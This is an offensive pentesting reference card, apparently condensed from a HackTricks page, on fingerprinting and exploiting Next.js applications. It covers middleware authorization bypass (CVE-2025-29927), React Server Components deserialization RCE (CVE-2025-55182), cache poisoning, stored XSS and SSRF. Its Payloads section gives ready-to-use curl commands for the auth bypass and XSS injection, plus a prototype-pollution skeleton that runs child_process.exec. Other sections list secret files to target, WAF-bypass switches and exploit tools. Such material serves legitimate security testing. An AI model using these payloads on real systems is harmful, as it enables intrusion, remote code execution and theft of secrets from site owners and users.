# Next.js

`network-services-pentesting/pentesting-web/nextjs.md` · **tech** · [raw HackTricks page](../../../knowledge/raw/network-services-pentesting/pentesting-web/nextjs.md)

> Fingerprinting and attacking Next.js apps - route/manifest recon, middleware auth bypasses (CVE-2025-29927 and alternate-URL variants), Server Action hash enumeration, and RSC Flight deserialization RCE (React2Shell / CVE-2025-55182).

## Fire when you see (fingerprints)
- /_next/static/<buildId>/ asset URLs and _buildManifest.js / _ssgManifest.js
- "buildId":"..." and __NEXT_DATA__ script in HTML
- /_next/static/chunks/app/ (App Router) vs pages/ (Pages Router)
- Next-Action request header on POSTs to a common endpoint (Server Actions)
- Responses with Content-Type text/x-component (RSC Flight stream)
- x-nextjs-prerender, x-nextjs-data, x-middleware-subrequest, Vary: Rsc / _rsc cache key
- 307 redirect to /api/auth/signin (next-auth / middleware gate)
- /_next/data/<buildId>/<page>.json data routes
- createServerReference(...) and callServer in minified JS chunks
- 'use server' directive (React Server Functions); react-server-dom-webpack/parcel/turbopack in bundle
- next.config.js, middleware.ts/proxy.ts artifacts; NEXT_PUBLIC_ env vars in bundle


## Detection
- Grab buildId from root HTML or /_next script tags, fetch /_next/static/<buildId>/_buildManifest.js and extract sortedPages route list
- CVE-2025-29927: send x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware on a protected route, 307->200 with protected data confirms bypass; Nuclei CVE-2025-29927.yaml
- Alternate-URL middleware bypass: replay .rsc / .segments/...segment.rsc URLs (App Router) or /_next/data/<buildId>/account.json without locale prefix / cookies and compare to redirecting HTML URL
- Dynamic-route param normalization bypass: compare path seen by middleware vs param consumed by page using externally-supplied query encodings
- x-nextjs-data: 1 middleware redirect turns Location into x-nextjs-redirect header -> test shared-cache poisoning with cache-busting URL
- React2Shell safe-check: malformed multipart Flight request; vulnerable server returns HTTP/500 with E{"digest" substring (patched returns 200/400)
- RSC cache poisoning (CVE-2025-49005): prime route with Accept: text/x-component then fetch without Accept; JSON Flight instead of HTML = poisonable
- Header-reflection SXSS: send Rsc: 1 to dynamic route, check query reflection after __PAGE__ and whether Content-Type can be pre-seeded
- Inventory Server Functions: rg -n "'use server';" -g"*.{js,ts,jsx,tsx}" app/
- Enumerate Server Action hashes: regex createServerReference in JS chunks + resolve names via source maps when productionBrowserSourceMaps enabled


## Exploitation
- Middleware authorization bypass via x-middleware-subrequest header (CVE-2025-29927, <12.3.5/13.5.9/14.2.25/15.2.3)
- Middleware coverage gaps: reach protected page props/RSC data through .rsc transport URL, locale-less data JSON, or query-encoded dynamic route param
- RSC Flight deserialization prototype-pollution -> RCE (CVE-2025-55182, react-server-dom-* 19.0.0-19.2.0 / Next 15.x-16.x): $-reference chain pollutes Object.prototype.then, rebinds _formData.get to Function constructor, executes _prefix JS via child_process
- RSC DoS & source disclosure (CVE-2025-55184/67779/55183): malformed Flight payloads cause infinite resolver loop or serialize other actions' compiled code
- RSC cache poisoning (CVE-2025-49005): missing Vary lets text/x-component response be cached and served to HTML-expecting browsers
- Header reflection + RSC content-type confusion -> stored/0-click SXSS via CDN cache poisoning; amplify with cached Refresh: 0 bounce from high-traffic page
- Server Action enumeration: map Next-Action hash to function name, swap hash in template POST to exercise hidden actions and test their authz
- Client-side: dangerouslySetInnerHTML XSS, client-side template injection (ejs.render), Client Path Traversal (CSPT) in client-generated /api/files/<path> -> CSRF-like state change
- Config/LFI targets: .env, .next/routes-manifest.json, .next/build-manifest.json, .next/server/pages/api/auth/[...nextauth].js (NextAuth fallback passwords), next.config.js
- SSRF via next/image optimizer when remotePatterns hostname is ** or user-upload host; open redirect via NextResponse.redirect of user url param; SECRET_API_KEY leaked through next.config.js env


## Escalation
- Middleware bypass (status change) -> confirmed access only when protected props/RSC data returned without session
- RSC Flight prototype pollution -> arbitrary JS -> require('child_process').exec() OS command execution in Node process
- Header-reflection reflected XSS -> stored XSS via CDN cache poisoning -> 0-click when a high-traffic page bounces victims to the poisoned key
- RSC cache poisoning single priming request -> replace page HTML with raw Flight for all later visitors
- buildManifest route enumeration -> drives auth testing and hidden endpoint discovery


## Bypasses
- react2shell-scanner --waf-bypass, --vercel-waf-bypass, --windows switches adjust payload layout / OS commands
- x-middleware-subrequest repeated to hit MAX_RECURSION_DEPTH; add header to every request (Burp Match/Replace) so subresources don't redirect
- Middleware matchers often exclude _next/static, _next/image, favicon.ico - so static assets may not expose the reflection primitive
- Turbopack middleware builds needed follow-up fixes (15.5.18/16.2.6) beyond initial segment-prefetch fix


## Payloads
```
curl -i http://target/docs -H "x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware"
nuclei -u https://target.example -t http/cves/2025/CVE-2025-29927.yaml
build=$(curl -s http://target/ | grep -oE '"buildId":"[^"]+"' | cut -d: -f2 | tr -d '"'); curl -s http://target/_next/static/${build}/_buildManifest.js
Flight RCE skeleton: {"then":"$1:__proto__:then",...,"_response":{"_prefix":"require('child_process').exec('id')","_formData":{"get":"$1:constructor:constructor"}}}
curl -isk -H 'Rsc: 1' -H 'Content-Type: text/html' 'https://target.tld/account?pwn=<img src=x onerror=alert(1)>'
curl -isk -H 'Refresh: 0; https://target.tld/account?pwn=<img src=x onerror=alert(1)>' 'https://target.tld/'
curl -k -H "Accept: text/x-component" https://target/app/dashboard (prime) then curl -k https://target/app/dashboard
python3 scanner.py -u https://target.tld --path /app/api/submit --safe-check
createServerReference\)"([a-f0-9]{40,})",\w+\.callServer,void 0,\w+\.findSourceMapURL,"([^"]+)"\)
/_next/data/<buildId>/account.json (locale-less data route)
```


## Tools
- NextjsServerActionAnalyzer (Burp extension) - github.com/Adversis/NextjsServerActionAnalyzer
- assetnote/react2shell-scanner
- CVE-2025-55182-exp (github.com/Spritualkb)
- Nuclei template http/cves/2025/CVE-2025-29927.yaml
- curl, rg (ripgrep), Burp Repeater/Match-Replace


## Notes
- App Router (create-next-app default) silently turns every route into an RSC-capable endpoint; RSC deployments can be exploitable even without explicit RSFs
- React2Shell version coverage: react-server-dom-* vulnerable 19.0.0 / 19.1.0-19.1.1 / 19.2.0, patched 19.0.1 / 19.1.2 / 19.2.1; Next stable 15.0.0-16.0.6 affected, patch trains 15.0.5/15.1.9/15.2.6/15.3.6/15.4.8/15.5.7/16.0.7; canary 14.3.0-canary.77+ unpatched
- Server Action name disclosure is not itself a vuln - use it to guide authz testing; hashes rotate per build, de-dupe by function name
- (500 + E{"digest") is the most reliable published remote oracle for Flight deserialization bugs
- CVE-2024-46982 cache-policy scope applies to non-dynamic Pages Router SSR only (excludes App Router-only and Vercel); historical fixes 13.5.7/14.2.10
- Also affected by alternate-URL middleware bypasses: fixed 15.5.16/16.2.5 with Turbopack follow-ups


## Related
- cors-bypass.md
- deserialization/nodejs-proto-prototype-pollution/README.md
- xss-cross-site-scripting (SSR serialized state in <script>)
- react.md
- cache-deception/index.html
- server-side-request-forgery (next/image optimizer)



## Added from completeness review (2026-12-03)
_Primitives the adversarial card-vs-raw review found worth surfacing (the full page is in `knowledge/raw/`):_

- CORS misconfiguration section weakened: the raw documents Access-Control-Allow-Origin: '*' + wide method allowance on Route Handlers and centralized CORS in middleware.ts (matcher /api/:path*) as an exploitable misconfig. The card demotes this to a single 'related' link (cors-bypass.md) with no fingerprint/test step, so a hunter would not think to audit API-route CORS.
- next.config.js webpack alias module-exposure omitted entirely: raw shows config.resolve.alias['@sensitive'] bundling a server secret-folder into client code (reconstruct dir structure / leak secrets via source maps). Absent from the card.
